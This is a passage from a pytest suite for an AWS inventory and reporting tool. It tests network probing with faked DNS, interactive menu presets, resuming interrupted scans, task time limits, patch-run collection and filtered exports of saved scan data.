            raise socket.gaierror(socket.EAI_NONAME, "Name or service not known")
        if host.startswith("blackhole"):
            raise socket.timeout("timed out")
        return Conn()
    def resolve(host, port, *a, **k):
        if not host.startswith("blackhole"):
            fake((host, port))                 # same DNS behaviour as the fake connection
        return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("192.0.2.1", port))]
    monkeypatch.setattr(sess.socket, "create_connection", fake)
    monkeypatch.setattr(sess.socket, "getaddrinfo", resolve)
    monkeypatch.setattr(sess._Probe, "resolver_works", False)
    p = sess._Probe()
    # no lookup has ever been answered: a resolver that only says "try again" means no DNS at all
    assert p.reachable("https://busy0.us-east-1.amazonaws.com") is False
    assert "no DNS resolver answered" in p.reason("busy0.us-east-1.amazonaws.com")
    assert p.reachable("https://flaky.us-east-1.amazonaws.com") is True and calls["flaky.us-east-1.amazonaws.com"] >= 3
    assert p.reachable("https://busy.us-east-1.amazonaws.com") is True        # resolver works but is busy
    assert p.reachable("https://nxdomain.sa-west-1.amazonaws.com") is False
    assert p.reason("nxdomain.sa-west-1.amazonaws.com") == "DNS name not found"
    assert p.reachable("https://blackhole.us-east-1.amazonaws.com") is False
    assert "timed out" in p.reason("blackhole.us-east-1.amazonaws.com")
    assert calls["nxdomain.sa-west-1.amazonaws.com"] == 1

    # at most CLOUDSITREP_PROBE_PARALLEL tests at once
    monkeypatch.setenv("CLOUDSITREP_PROBE_PARALLEL", "3")
    live, peak, lock = [0], [0], threading.Lock()

    def slow(addr, timeout=None):
        with lock:
            live[0] += 1
            peak[0] = max(peak[0], live[0])
        _time.sleep(0.02)
        with lock:
            live[0] -= 1
        return Conn()
    monkeypatch.setattr(sess.socket, "create_connection", slow)
    monkeypatch.setattr(sess.socket, "getaddrinfo",
                        lambda h, port, *a, **k: [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("192.0.2.1", port))])
    p = sess._Probe()
    ts = [threading.Thread(target=p.reachable, args=(f"https://h{n}.us-east-1.amazonaws.com",)) for n in range(20)]
    [t.start() for t in ts]
    [t.join() for t in ts]
    assert peak[0] <= 3


@mock_aws
def test_no_route_message_names_the_reason(only_some_routes):
    from cloudsitrep.session import NoNetworkRoute
    blocked, _ = only_some_routes
    blocked.add("ssm.")
    with pytest.raises(NoNetworkRoute) as err:
        AwsContext().client("ssm", REGION).describe_parameters()
    msg = str(err.value)
    assert "timed out" in msg and "CLOUDSITREP_PROBE=off" in msg and "com.amazonaws.us-east-1.ssm" in msg


@mock_aws
def test_account_monitoring_skips_services_not_offered(monkeypatch):
    from cloudsitrep.session import AwsContext as Ctx
    real = Ctx.service_regions
    monkeypatch.setattr(Ctx, "service_regions",
                        lambda self, svc: {"us-west-2"} if svc in ("guardduty", "inspector2") else real(self, svc))
    res = run_scan(AwsContext(), select(["account_monitoring"]), [REGION], quiet=True)
    row = res.rows["account_monitoring"][0]
    assert row["GuardDuty"] == row["Inspector"] == "Not offered in this region"
    assert not res.errors
    from cloudsitrep.opschecks import run_ops_checks
    found, _ = run_ops_checks(res)
    assert not [f for f in found if f.check.startswith("GuardDuty")]


def test_scan_says_what_is_still_running(monkeypatch, capsys):
    """A long task (a big account's slow API) is named while the rest of the scan waits on it."""
    import time as _time
    from cloudsitrep import runner
    from cloudsitrep.registry import Collector

    monkeypatch.setattr(runner, "HEARTBEAT_SECONDS", 0.2)
    slow = Collector("slow_thing", "Slow Thing", "ops", "ec2", lambda ctx: (_time.sleep(0.9), [])[1])
    fast = Collector("fast_thing", "Fast Thing", "ops", "ec2", lambda ctx: [])

    class Fake:
        account, partition, arn, fips = "123456789012", "aws", "arn:aws:iam::123456789012:user/x", False
        unreachable = set()

        def service_regions(self, s):
            return set()
    runner.run_scan(Fake(), [slow, fast], [REGION], quiet=False)
    err = capsys.readouterr().err
    assert "still running: slow_thing us-east-1" in err and "fast_thing" not in err.split("still running")[1]


@mock_aws
def test_menu_presets_remember_answers_and_repeat(tmp_path, monkeypatch, capsys, menu_env):
    """2 = patching preset; the answers are saved, and the next run repeats them with two Enters."""
    import cloudsitrep.cli as cli
    calls = []
    monkeypatch.setattr(cli, "do_scan", lambda *a, **k: calls.append((a, k)) or 0)
    answers = iter(["2", "1", "Prod", "n", "2", "Acme Corp", "", ""])
    monkeypatch.setattr("builtins.input", lambda *_: next(answers))
    assert main(["menu"]) == 0
    (profile, regions, services, formats, out), kw = calls[0]
    assert services == ["core", "ssm", "patching"] and regions == ["us"] and formats == ["xlsx", "html"]
    assert kw["account_name"] == "Prod" and kw["organization"] == "Acme Corp" and kw["fips"] is False
    assert out == menu_env                                  # one default folder, whichever way it starts
    printed = capsys.readouterr().out
    assert "./run.sh -s core,ssm,patching -r us -f xlsx,html -n Prod --organization 'Acme Corp' --marking CUI --no-fips" in printed \
        or os.name == "nt"
    saved = json.loads((menu_env / ".cloudsitrep-menu.json").read_text())
    assert saved["services"] == ["core", "ssm", "patching"] and saved["classification"] == "cui" and "cui" not in saved
    assert kw["marking"] == "CUI"
    assert POSIX_MODES is False or oct((menu_env / ".cloudsitrep-menu.json").stat().st_mode)[-3:] == "600"
    # repeat: Enter (default = 3, repeat last scan), Enter (start)
    prompts = []
    answers = iter(["", ""])
    monkeypatch.setattr("builtins.input", lambda p="": prompts.append(p) or next(answers))
    assert main(["menu"]) == 0
    assert calls[1] == calls[0] and len(prompts) == 2 and "[3]" in prompts[0]


@mock_aws
def test_menu_validates_and_cancels_cleanly(tmp_path, monkeypatch, capsys, menu_env):
    import cloudsitrep.cli as cli
    monkeypatch.setattr(cli, "do_scan", lambda *a, **k: 0)
    # custom; groups "9,x" (invalid) then "1-2"; no types; regions 3 with a bad name, then a good one;
    # formats default; folder default; name blank; FIPS n; classification 2 (CUI), org blank; "n" at Start -> nothing runs
    answers = iter(["4", "9,x", "1-2", "n", "3", "us-east-1,us-moon-1", "us-east-1", "", "", "", "n", "2", "", "", "n"])
    monkeypatch.setattr("builtins.input", lambda *_: next(answers))
    assert main(["menu"]) == 1
    out = capsys.readouterr().out
    assert "Not on the list: 9, x" in out and "Unknown region(s): us-moon-1" in out and "Cancelled" in out
    assert "--marking CUI" in out and _shown("-s", "core,ssm") in out
    assert not (menu_env / ".cloudsitrep-menu.json").exists()      # nothing saved for a cancelled scan

    def interrupt(*_):
        raise KeyboardInterrupt
    monkeypatch.setattr("builtins.input", interrupt)
    assert main(["menu"]) == 130 and "Cancelled - nothing was scanned" in capsys.readouterr().out


def test_interrupted_scan_resumes_where_it_stopped(tmp_path):
    """A CloudShell session that times out kills the scan; the next run skips the finished tasks."""
    from datetime import datetime, timezone
    from cloudsitrep import runner
    from cloudsitrep.registry import Collector
    from cloudsitrep.resume import Checkpoint

    calls = {"a": 0, "b": 0}
    t = datetime(2026, 12, 16, 6, 0, tzinfo=timezone.utc)
    state = {"break_b": True}

    def a(ctx):
        calls["a"] += 1
        ctx.note("Throttling", "one detail call throttled")
        return [{"Id": "x", "When": t, "Tags": {"k": "v"}}]

    def b(ctx):
        calls["b"] += 1
        if state["break_b"]:
            raise RuntimeError("session ended")          # stands in for the process being killed mid-task
        return [{"Id": "y"}]
    cols = [Collector("a_thing", "A", "ops", "ec2", a), Collector("b_thing", "B", "ops", "ec2", b)]

    class Fake:
        account, partition, arn, fips = "123456789012", "aws", "arn:aws:iam::123456789012:user/x", False
        unreachable = set()

        def service_regions(self, s):
            return set()
    cp = Checkpoint(tmp_path, "123456789012", "aws", False, cols, [REGION, "us-west-2"])
    first = runner.run_scan(Fake(), cols, [REGION, "us-west-2"], quiet=True, checkpoint=cp)
    assert calls == {"a": 2, "b": 2} and len(first.rows["a_thing"]) == 2
    state["break_b"] = False
    cp2 = Checkpoint(tmp_path, "123456789012", "aws", False, cols, [REGION, "us-west-2"])
    second = runner.run_scan(Fake(), cols, [REGION, "us-west-2"], quiet=True, checkpoint=cp2)
    assert calls == {"a": 2, "b": 4}                      # a: resumed, not re-run; b: failed, so re-run
    assert second.rows["a_thing"] == first.rows["a_thing"] and second.rows["a_thing"][0]["When"] == t
    assert len(second.rows["b_thing"]) == 2
    assert [e["Code"] for e in second.errors] == ["Throttling", "Throttling"]   # notes come back too
    assert POSIX_MODES is False or all(oct(f.stat().st_mode)[-3:] == "600" for f in cp2.dir.iterdir())
    # a different selection never reuses it
    other = Checkpoint(tmp_path, "123456789012", "aws", False, cols[:1], [REGION, "us-west-2"])
    assert other.load() == {}
    cp2.clear()
    assert not (tmp_path / ".cloudsitrep-resume").exists()


def test_resume_age_is_per_task_and_saving_does_not_refresh_old_tasks(tmp_path, monkeypatch):
    """A chain of interrupted runs must not keep old task data alive: each file ages on its own."""
    import gzip
    from datetime import datetime, timedelta, timezone
    from cloudsitrep import resume
    from cloudsitrep.registry import Collector
    cols = [Collector("a_thing", "A", "ops", "ec2", lambda ctx: []), Collector("b_thing", "B", "ops", "ec2", lambda ctx: [])]
    cp = resume.Checkpoint(tmp_path, "123456789012", "aws", False, cols, [REGION])
    cp.save("a_thing", REGION, [{"Id": "old"}], [])
    # age the first task: rewrite its own collected time to 20 hours ago
    f = cp.dir / cp._name("a_thing", REGION)
    with gzip.open(f, "rt", encoding="utf-8") as fh:
        data = json.load(fh)
    old = datetime.now(timezone.utc) - timedelta(hours=20)
    data["collected"] = old.isoformat()
    with gzip.open(f, "wt", encoding="utf-8") as fh:
        json.dump(data, fh)
    cp.save("b_thing", REGION, [{"Id": "new"}], [])          # saving a new task must not refresh the old one
    done = cp.load()
    assert list(done) == [("b_thing", REGION)] and done[("b_thing", REGION)][0] == [{"Id": "new"}]
    assert (datetime.now(timezone.utc) - done[("b_thing", REGION)][2]).total_seconds() < 60
    assert not f.exists()                                    # the stale file is deleted
    # nothing usable left: the folder goes too
    monkeypatch.setenv("CLOUDSITREP_RESUME_HOURS", "0.000001")
    time.sleep(0.05)
    assert cp.load() == {} and not cp.dir.exists()


def test_resumed_tasks_are_recorded_and_shown_in_the_report(tmp_path):
    from datetime import datetime, timedelta, timezone
    from openpyxl import load_workbook
    from cloudsitrep import runner
    from cloudsitrep.audit import _resumed_record
    from cloudsitrep.registry import Collector
    from cloudsitrep.resume import Checkpoint

    cols = [Collector("a_thing", "A", "ops", "ec2", lambda ctx: [{"Id": "x"}])]

    class Fake:
        account, partition, arn, fips = "123456789012", "aws", "arn:aws:iam::123456789012:user/x", False
        unreachable = set()

        def service_regions(self, s):
            return set()
    regs = [REGION, "us-west-2"]
    cp = Checkpoint(tmp_path, "123456789012", "aws", False, cols, regs)
    fresh = runner.run_scan(Fake(), cols, regs, quiet=True, checkpoint=cp)
    assert "resumed" not in fresh.extras and _resumed_record(fresh) == {"tasks": 0, "oldest_collected_utc": None}
    wb = load_workbook(runner_write(fresh, tmp_path / "f.xlsx"))
    assert "Resumed data" not in [r[0] for r in wb["Summary"].iter_rows(values_only=True)]
    # age one of the two saved tasks by 3 hours, then resume both
    import gzip
    f = cp.dir / cp._name("a_thing", "us-west-2")
    with gzip.open(f, "rt", encoding="utf-8") as fh:
        data = json.load(fh)
    older = datetime.now(timezone.utc) - timedelta(hours=3)
    data["collected"] = older.isoformat()
    with gzip.open(f, "wt", encoding="utf-8") as fh:
        json.dump(data, fh)
    second = runner.run_scan(Fake(), cols, regs, quiet=True,
                             checkpoint=Checkpoint(tmp_path, "123456789012", "aws", False, cols, regs))
    r = second.extras["resumed"]
    assert r["tasks"] == 2 and abs((r["oldest"] - older).total_seconds()) < 1
    merged = runner.merge_results([second, second])
    assert merged.extras["resumed"]["tasks"] == 4 and merged.extras["resumed"]["oldest"] == r["oldest"]
    assert _resumed_record(second)["tasks"] == 2 and _resumed_record(second)["oldest_collected_utc"].endswith("+00:00")
    wb = load_workbook(runner_write(second, tmp_path / "s.xlsx"))
    rows = {r[0]: r[1] for r in wb["Summary"].iter_rows(values_only=True) if r and r[0]}
    assert "2 task(s) carried over from an interrupted run" in rows["Resumed data"]
    assert older.strftime("%Y-%m-%d %H:%M:%S") in rows["Resumed data"]
    props = {p.name: p.value for p in wb.custom_doc_props.props}
    assert props["Resumed tasks"] == rows["Resumed data"]


def runner_write(res, path):
    from cloudsitrep.output import write_xlsx
    return write_xlsx(res, path, "")


@mock_aws
def test_cli_resume_clears_after_report_and_no_resume_starts_over(tmp_path, monkeypatch):
    from cloudsitrep import resume
    out = tmp_path / "out"
    seed()
    # simulate an earlier interrupted run: one finished task on disk
    aws = AwsContext()
    cols = select(["vpcs"])
    cp = resume.Checkpoint(out, aws.account, aws.partition, aws.fips, cols, [REGION], {REGION})  # -r: the scope
    cp.save("vpcs", REGION, [{"VpcId": "vpc-from-checkpoint", "Name": "", "FlowLogsEnabled": True}], [])
    assert main(["scan", "-r", REGION, "-s", "vpcs", "-o", str(out), "-q", "--no-zip", "-f", "json"]) == 0
    js = json.loads(next(out.glob("*.json")).read_text())
    assert "vpc-from-checkpoint" in json.dumps(js)           # resumed from the checkpoint
    assert not (out / ".cloudsitrep-resume").exists()         # report written: checkpoint gone
    assert "Resuming" in (out / "last-run.log").read_text()
    cp.save("vpcs", REGION, [{"VpcId": "vpc-from-checkpoint"}], [])
    for f in out.glob("*.json"):
        f.unlink()
    assert main(["scan", "-r", REGION, "-s", "vpcs", "-o", str(out), "-q", "--no-zip", "-f", "json",
                 "--no-resume"]) == 0
    monkeypatch.delenv("CLOUDSITREP_RESUME", raising=False)
    assert "vpc-from-checkpoint" not in next(out.glob("*.json")).read_text()


@mock_aws
def test_task_time_limit_stops_a_stuck_task(monkeypatch):
    import time as _time
    from cloudsitrep.registry import Collector
    monkeypatch.setenv("CLOUDSITREP_TASK_MINUTES", "0.01")           # 0.6 s
    seed()
    reached = []

    def stuck(ctx):
        ec2 = ctx.client("ec2")
        _time.sleep(1.0)                                              # stuck past the limit ...
        ec2.describe_vpcs()                                           # ... so its next AWS call stops it
        reached.append("after")
        return [{"x": 1}]
    res = run_scan(AwsContext(), [Collector("stuck_thing", "Stuck", "ops", "ec2", stuck)], [REGION], quiet=True)
    err = next(e for e in res.errors if e["Collector"] == "stuck_thing")
    assert err["Code"] == "TaskTimeout" and "CLOUDSITREP_TASK_MINUTES" in err["Message"]
    assert not res.rows["stuck_thing"] and not reached
    # without a limit (0 = off) the same task completes
    monkeypatch.setenv("CLOUDSITREP_TASK_MINUTES", "0")
    res = run_scan(AwsContext(), [Collector("stuck_thing", "Stuck", "ops", "ec2", stuck)], [REGION], quiet=True)
    assert res.rows["stuck_thing"] and not res.errors


@mock_aws
def test_patch_runs_cost_a_few_calls_on_a_big_fleet(monkeypatch):
    """A fleet that scans daily: 60 patch runs in 30 days, 3 with errors. Only those 3 are opened."""
    from datetime import datetime, timezone
    from cloudsitrep.collectors import patchops
    calls = {"ListCommands": 0, "ListCommandInvocations": 0}
    t = datetime(2026, 12, 15, tzinfo=timezone.utc)
    cmds = [{"CommandId": f"c-{n:02d}", "Parameters": {"Operation": ["Scan" if n % 7 else "Install"]},
             "Status": "Failed" if n in (3, 20, 41) else "Success", "ErrorCount": 2 if n in (3, 20, 41) else 0,
             "DeliveryTimedOutCount": 0, "RequestedDateTime": t.replace(hour=n % 24, day=1 + n // 3)} for n in range(60)]

    def list_commands(p):
        calls["ListCommands"] += 1
        return {"Commands": cmds if p["Filters"][0]["value"] == "AWS-RunPatchBaseline" else []}

    def invocations(p):
        calls["ListCommandInvocations"] += 1
        return {"CommandInvocations": [{"CommandId": p["CommandId"], "InstanceId": f"i-{k:017x}",
                                        "Status": "Failed" if k < 2 else "Success",
                                        "RequestedDateTime": t} for k in range(1500)][:50]}
    monkeypatch.setitem(AWS_FAKES, "ListCommands", list_commands)
    monkeypatch.setitem(AWS_FAKES, "ListCommandInvocations", invocations)
    res = run_scan(AwsContext(), select(["patch_runs"]), [REGION], quiet=True)
    assert calls == {"ListCommands": 2, "ListCommandInvocations": 3}
    assert {r["InstanceId"] for r in res.rows["patch_runs"]} == {f"i-{k:017x}" for k in range(2)}
    assert res.rows["patch_runs"][0]["Failed30d"] == 3
    # more failing runs than the cap: the newest are read, and the report says so
    for c in cmds:
        c.update(Status="Failed", ErrorCount=1)
    calls.update(ListCommands=0, ListCommandInvocations=0)
    res = run_scan(AwsContext(), select(["patch_runs"]), [REGION], quiet=True)
    assert calls["ListCommandInvocations"] == patchops.MAX_FAILED_COMMANDS
    assert any(e["Code"] == "PatchRunsCapped" and e["Severity"] == "info" for e in res.errors)


# ---------------------------------------------------------------- export / drill-down

def _two_instances():
    ec2 = boto3.client("ec2", region_name=REGION)
    ami = ec2.describe_images(Owners=["amazon"])["Images"][0]["ImageId"]
    ids = [ec2.run_instances(ImageId=ami, MinCount=1, MaxCount=1, InstanceType="t3.micro",
                             TagSpecifications=[{"ResourceType": "instance",
                                                 "Tags": [{"Key": "Name", "Value": n}]}])["Instances"][0]["InstanceId"]
           for n in ("web-run", "web-stop")]
    ec2.stop_instances(InstanceIds=[ids[1]])
    return ids


def _export_rows(path, sheet="EC2 Instances"):
    ws = load_workbook(path)[sheet]
    rows = [[c.value for c in r] for r in ws.iter_rows()]
    hdr = next(i for i, r in enumerate(rows) if "InstanceId" in r)
    return rows[:hdr], [dict(zip(rows[hdr], r)) for r in rows[hdr + 1:]]


@mock_aws
def test_export_from_saved_scan_data(tmp_path, capsys):
    """Every scan saves its sheets (owner-only); export then writes just the rows asked for."""
    _two_instances()
    out = tmp_path / "out"
    assert main(["scan", "-r", REGION, "-s", "ec2_instances", "-o", str(out), "-q"]) == 0
    snaps = list((out / ".cloudsitrep-data").glob("*.json.gz"))
    assert len(snaps) == 1
    if POSIX_MODES:
        assert oct(snaps[0].stat().st_mode & 0o777) == "0o600"
        assert oct((out / ".cloudsitrep-data").stat().st_mode & 0o777) == "0o700"
    capsys.readouterr()
    assert main(["export", "-s", "EC2 Instances", "--where", "state=STOPPED", "-o", str(out), "-q"]) == 0
    path = Path(capsys.readouterr().out.strip().splitlines()[-1])
    assert path.parent == (out / "exports").resolve() and path.suffix == ".xlsx" and "stopped" in path.name
    top, rows = _export_rows(path)
    assert [r["Name"] for r in rows] == ["web-stop"]
    assert top[0][0] == "FOR INTERNAL USE ONLY" and top[2][0].startswith("Account: ") and "Rows:" not in top[2][0]
    wb = load_workbook(path)
    assert wb.sheetnames == ["EC2 Instances"] and wb["EC2 Instances"].auto_filter.ref
    if POSIX_MODES:
        assert oct(path.stat().st_mode & 0o777) == "0o600"
    # several sheets and exclusion: everything but stopped; columns trimmed
    assert main(["export", "-s", "ec2_instances", "--where", "State!=stopped", "--columns", "Name,State",
                 "-o", str(out), "-q", "-f", "csv"]) == 0
    folder = Path(capsys.readouterr().out.strip().splitlines()[-1])
    text = (folder / "EC2 Instances.csv").read_text(encoding="utf-8").splitlines()
    assert text == ["Name,State", "web-run,running"]
    assert (folder / "_FOR INTERNAL USE ONLY - READ FIRST.txt").exists()


@mock_aws
def test_export_scan_now_collects_only_what_is_needed(tmp_path, capsys, monkeypatch):
    _two_instances()
    import cloudsitrep.cli as cli
    seen = {}
    real = cli.run_scan
    monkeypatch.setattr(cli, "run_scan", lambda aws, cols, regions, **kw: seen.setdefault(
        "keys", [c.key for c in cols]) and real(aws, cols, regions, **kw))
    out = tmp_path / "out"
    assert main(["export", "-s", "ec2_instances", "--where", "State=running", "--scan", "-r", REGION,
                 "-o", str(out), "-q"]) == 0
    assert seen["keys"] == ["ec2_instances", "disk_space"]     # its disk columns come from Disk Space
    path = Path(capsys.readouterr().out.strip().splitlines()[-1])
    assert [r["Name"] for r in _export_rows(path)[1]] == ["web-run"]
    # no report, history or zip - just the export and the saved data for the next one
    assert sorted(p.name for p in out.iterdir()) == [".cloudsitrep-data", "exports", "last-run.log"]
    # the saved data can be exported again with another filter, without scanning
    assert main(["export", "-s", "ec2_instances", "--where", "Name~stop", "-o", str(out), "-q"]) == 0


def test_export_errors_are_usage_errors(tmp_path, capsys):
    from cloudsitrep import export as ex
    from cloudsitrep.cli import save_export_data
    out = tmp_path / "out"
    assert main(["export", "-s", "ec2_instances", "-o", str(out), "-q"]) == 2
    assert "no saved scan data" in capsys.readouterr().err
    assert main(["export", "-s", "nope", "-o", str(out)]) == 2
    assert main(["export", "-s", "ec2_instances", "--where", "State", "-o", str(out)]) == 2
    assert main(["export", "-s", "ec2_instances", "-f", "html", "-o", str(out)]) == 2
    res = _synthetic({"ec2_instances": [{"InstanceId": "i-1", "Name": "a", "State": "running"}]})
    save_export_data(res, out, "Prod", quiet=True)
    capsys.readouterr()
    # a typo in a column must not silently export every row
    assert main(["export", "-s", "ec2_instances", "--where", "Stat=stopped", "-o", str(out), "-q"]) == 2
    assert "no column 'Stat'" in capsys.readouterr().err
    # a sheet the saved scan doesn't have: suggest --scan
    assert main(["export", "-s", "rds_instances", "-o", str(out), "-q"]) == 2
    assert "--scan" in capsys.readouterr().err
    assert ex.list_snapshots(out) and "ec2_instances" in ex.list_text(out)
    assert main(["export", "--list", "-o", str(out)]) == 0


def test_export_filters_and_views():
    from cloudsitrep import export as ex
    f = ex.parse_where("ec2_instances.State=running, stopped")
    assert (f.view, f.column, f.op, f.values) == ("ec2_instances", "State", "=", ["running", "stopped"])
    assert ex.parse_where("Name~web").op == "~" and ex.parse_where("Severity!=Low").op == "!="
    rows = [{"Name": "web1", "State": "running", "Region": "us-east-1"},
            {"Name": "db1", "State": "stopped", "Region": "us-west-2"},
            {"Name": "web2", "State": "stopped", "Region": "us-east-1"}]
    assert [r["Name"] for r in ex.apply_filters(rows, [ex.parse_where("Name~WEB"),
                                                      ex.parse_where("State=stopped")])] == ["web2"]
    assert ex.filter_columns(rows)[0][0] == "State"           # the useful column first, with counts
    assert dict(ex.filter_columns(rows)[0][1]) == {"stopped": 2, "running": 1}
    assert ex.resolve_views(["stack"]) and ex.resolve_views(["Operations Checks"]) == ["operations_checks"]
    assert ex.scan_services(["ssm_not_managed", "ec2_instances"]) == ["ec2_instances", "ssm_managed_nodes", "disk_space"]
    assert ex.scan_services(["operations_checks"]) == ["all"]
    # report sheets come out of the scan too (End of Support from EC2 operating systems, ...)
    res = _synthetic({"ec2_instances": [{"InstanceId": "i-1", "Name": "a", "State": "running",
                                         "OS": "Windows Server 2012 R2"}]})
    views = ex.build_views(res)
    assert "ec2_instances" in views and "end_of_support" in views


def _shown(*args):
    """These arguments as the "same command" line shows them on this system (quoting differs)."""
    from cloudsitrep.export import shell_line
    return shell_line(list(args)).split(" ", 1)[1]


def _sheet_no(key):
    """What to type in the export menu to pick a sheet: its title (a search; an exact title wins)."""
    from cloudsitrep import export as ex
    return ex.view_title(key)


def test_menu_export_drills_down_from_saved_data(tmp_path, monkeypatch, capsys, menu_env):
    """6 = export; 1 = last scan's data; EC2 Instances; filter column 1 (State), value 2 (stopped), keep; xlsx; confirm.
    (The running/stopped question is answered All here; the generic filter list does the work.)"""
    from cloudsitrep.cli import save_export_data
    res = _synthetic({"ec2_instances": [{"InstanceId": f"i-{n}", "Name": n, "State": st}
                                        for n, st in (("a", "running"), ("b", "running"), ("c", "stopped"))]})
    save_export_data(res, menu_env, "Prod", quiet=True)
    answers = iter(["6", "1", _sheet_no("ec2_instances"), "1", "1", "2", "", "", ""])    # ... keep (1), format, export now
    monkeypatch.setattr("builtins.input", lambda *_: next(answers))
    assert main(["menu"]) == 0
    printed = capsys.readouterr().out
    assert "--where ec2_instances.State=stopped" in printed
    path = Path(printed.strip().splitlines()[-1])
    assert [r["Name"] for r in _export_rows(path)[1]] == ["c"]
    from cloudsitrep.menu import load_settings
    assert load_settings()["export_views"] == ["ec2_instances"]


def _run_state_menu(monkeypatch, menu_env, sheet, rows, answers):
    from cloudsitrep.cli import save_export_data
    save_export_data(_synthetic({sheet: rows}), menu_env, "Prod", quiet=True)
    it = iter(["6", "1", _sheet_no(sheet)] + answers)
    monkeypatch.setattr("builtins.input", lambda *_: next(it))
    return main(["menu"])


def test_menu_export_running_stopped_question(monkeypatch, capsys, menu_env):
    rows = [{"InstanceId": f"i-{n}", "Name": n, "State": st, "Region": "us-east-1"}
            for n, st in (("a", "running"), ("b", "running"), ("c", "stopped"), ("d", "terminated"))]
    assert _run_state_menu(monkeypatch, menu_env, "ec2_instances", rows, ["3", "", "", ""]) == 0
    printed = capsys.readouterr().out
    assert "Stopped only" in printed and "Running only   (2)" in printed and "All            (4)" in printed
    assert "--where ec2_instances.State=stopped" in printed
    assert [r["Name"] for r in _export_rows(Path(printed.strip().splitlines()[-1]))[1]] == ["c"]


def test_menu_export_rds_available_is_running(monkeypatch, capsys, menu_env):
    rows = [{"DBInstanceIdentifier": "db1", "Status": "available"}, {"DBInstanceIdentifier": "db2", "Status": "stopped"}]
    assert _run_state_menu(monkeypatch, menu_env, "rds_instances", rows, ["2", "", "", ""]) == 0
    printed = capsys.readouterr().out
    assert "--where rds_instances.Status=available" in printed
    ws = load_workbook(Path(printed.strip().splitlines()[-1]))["RDS DB Instances"]
    assert "db1" in [c.value for r in ws.iter_rows() for c in r] and "db2" not in [c.value for r in ws.iter_rows() for c in r]


def test_menu_export_no_run_state_not_asked(monkeypatch, capsys, menu_env):
    rows = [{"Name": "a", "Region": "us-east-1"}, {"Name": "b", "Region": "us-west-2"}]
    assert _run_state_menu(monkeypatch, menu_env, "s3_buckets", rows, ["", "", ""]) == 0
    assert "Running only" not in capsys.readouterr().out


def test_menu_export_back_from_filter_list_returns_to_run_state(monkeypatch, capsys, menu_env):
    rows = [{"InstanceId": "i-1", "State": "running", "Region": "a"}, {"InstanceId": "i-2", "State": "stopped",
                                                                      "Region": "b"}]
    # stopped only, b at the filter list, then All, done, format
    assert _run_state_menu(monkeypatch, menu_env, "ec2_instances", rows, ["3", "b", "1", "", "", ""]) == 0
    out = capsys.readouterr().out
    assert out.count("Running only") == 2 and "--where" not in out


def test_cli_export_state(tmp_path, capsys):
    from cloudsitrep.cli import save_export_data
    out = tmp_path / "out"
    res = _synthetic({"ec2_instances": [{"InstanceId": "i-1", "Name": "a", "State": "running"},
                                        {"InstanceId": "i-2", "Name": "b", "State": "stopped"}],
                      "s3_buckets": [{"Name": "x"}]})
    save_export_data(res, out, "Prod", quiet=True)
    capsys.readouterr()
    assert main(["export", "-s", "ec2_instances", "--state", "stopped", "-o", str(out), "-q"]) == 0
    assert [r["Name"] for r in _export_rows(Path(capsys.readouterr().out.strip().splitlines()[-1]))[1]] == ["b"]
    assert main(["export", "-s", "s3_buckets", "--state", "stopped", "-o", str(out), "-q"]) == 2
    err = capsys.readouterr().err
    assert "--state" in err and "ec2_instances" in err


def test_menu_export_scan_now(tmp_path, monkeypatch, menu_env):
    """No saved data yet: the menu scans only what the picked sheets need, then offers filters."""
    import cloudsitrep.cli as cli
    calls = []
    monkeypatch.setattr(cli, "do_scan", lambda *a, **k: calls.append((a, k)) or 0)
    # sheet EC2 Instances; regions 1 (US); name, FIPS n, classification 1 (no credentials: all offered); start
    answers = iter(["6", _sheet_no("ec2_instances"), "1", "Prod", "n", "1", ""])
    monkeypatch.setattr("builtins.input", lambda *_: next(answers))
    assert main(["menu"]) == 0
    (profile, regions, services, formats, out, name), kw = calls[0]
    assert services == ["ec2_instances", "disk_space"] and regions == ["us"] and kw["use_history"] is False
    assert callable(kw["on_result"]) and name == "Prod"


@mock_aws
def test_no_xlsx_part_names_the_tool(tmp_path):
    """No generated workbook carries the tool's name: cells, sheet names, properties, headers, comments."""
    import datetime as dt
    import zipfile
    from cloudsitrep.output import write_all
    seed()
    res = run_scan(AwsContext(), select(["all"]), [REGION], workers=4, quiet=True)
    res.arn = "arn:aws:iam::123456789012:user/operator"
    res.marking, res.designation = "CUI", "Controlled by: Example Org"
    A = res.account
    res.rows.update({
        "cost_by_service": [{"Account": A, "Region": "global", "Service": "EC2", "LastMonth": 1200.0,
                             "MonthToDate": 600.0, "Currency": "USD", "LastMonthPeriod": "Nov 2026",
                             "MonthToDatePeriod": "x"}],
        "cost_forecast": [{"Account": A, "Region": "global", "Period": "Next month", "Forecast": 1300.0,
                           "Low": 1100.0, "High": 1500.0}],
        "ebs_volumes": [{"Account": A, "Region": REGION, "VolumeId": "vol-free", "SizeGiB": 500,
                         "VolumeType": "gp2", "State": "available"}],
        "elastic_ips": [{"Account": A, "Region": REGION, "PublicIp": "3.3.3.3", "AllocationId": "eipalloc-1",
                         "Associated": False}]})
    res.errors.append({"Collector": "vpcs", "Region": REGION, "Severity": "error",
                       "Code": "AccessDenied", "Message": "not authorized to perform ec2:DescribeVpcs"})
    paths = [p for p in write_all(res, tmp_path, ["xlsx"], "Example") if p.suffix == ".xlsx"]
    assert len(paths) == 2 and any(p.name.endswith(" - Scan Errors.xlsx") for p in paths)
    sheets = set(load_workbook(next(p for p in paths if "Scan Errors" not in p.name)).sheetnames)
    assert {"Cost Dashboard", "Savings Recommendations", "Fix Commands", "Operations Checks"} <= sheets
    for path in paths:
        with zipfile.ZipFile(path) as z:
            for name in z.namelist():
                data = z.read(name).lower()
                assert b"cloudsitrep" not in data and b"sitrep" not in data, f"{path.name}: {name}"
        assert load_workbook(path).properties.creator == "operator"


def test_multi_account_scan_reports_the_operator_not_the_assumed_role():
    import datetime as dt
    from cloudsitrep.runner import ScanResult, merge_results
    now = dt.datetime.now(dt.timezone.utc)
    role = "arn:aws:sts::222222222222:assumed-role/MemberReadOnly/session"
    parts = [ScanResult(a, "aws", role, [REGION], started=now, finished=now) for a in ("222222222222", "333333333333")]
    operator = "arn:aws:iam::111111111111:user/operator"
    assert merge_results(parts, arn=operator).arn == operator
    assert merge_results(parts).arn == role


def test_menu_back_steps_and_returns_to_main_menu(monkeypatch, capsys, menu_env):
    """b re-runs the previous question; at the first question it returns to the main menu (q still quits)."""
    import cloudsitrep.cli as cli
    calls, prompts = [], []
    monkeypatch.setattr(cli, "do_scan", lambda *a, **k: calls.append((a, k)) or 0)
